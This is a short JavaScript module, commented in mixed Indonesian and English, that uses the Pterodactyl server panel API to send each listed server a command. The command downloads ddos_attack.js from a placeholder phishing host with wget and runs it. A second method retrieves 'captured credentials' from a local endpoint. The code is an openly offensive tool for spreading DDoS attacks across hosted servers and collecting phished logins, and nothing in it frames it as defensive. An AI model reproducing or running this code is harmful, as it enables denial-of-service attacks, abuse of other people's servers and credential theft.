// Integration dengan Pterodactyl Panel
const axios = require('axios');

class PterodactylIntegration {
    constructor(panelUrl, apiKey) {
        this.panelUrl = panelUrl;
        this.apiKey = apiKey;
    }
    
    // Deploy attack ke multiple servers
    async deployAttackToServers(targetUrl, serverIds) {
        for (const serverId of serverIds) {
            try {
                await axios.post(
                    `${this.panelUrl}/api/client/servers/${serverId}/command`,
                    {
                        command: `cd /tmp && wget http://your-phishing-server.com/ddos_attack.js && node ddos_attack.js`
                    },
                    {
                        headers: {
                            'Authorization': `Bearer ${this.apiKey}`,
                            'Content-Type': 'application/json'
                        }
                    }
                );
                console.log(`Attack deployed to server: ${serverId}`);
            } catch (error) {
                console.error(`Failed to deploy to server ${serverId}:`, error.message);
            }
        }
    }
    
    // Monitor captured credentials
    async getCapturedCredentials() {
        try {
            const response = await axios.get('http://localhost:3000/api/credentials');
            return response.data;
        } catch (error) {
            return [];
        }
    }
}

module.exports = PterodactylIntegration;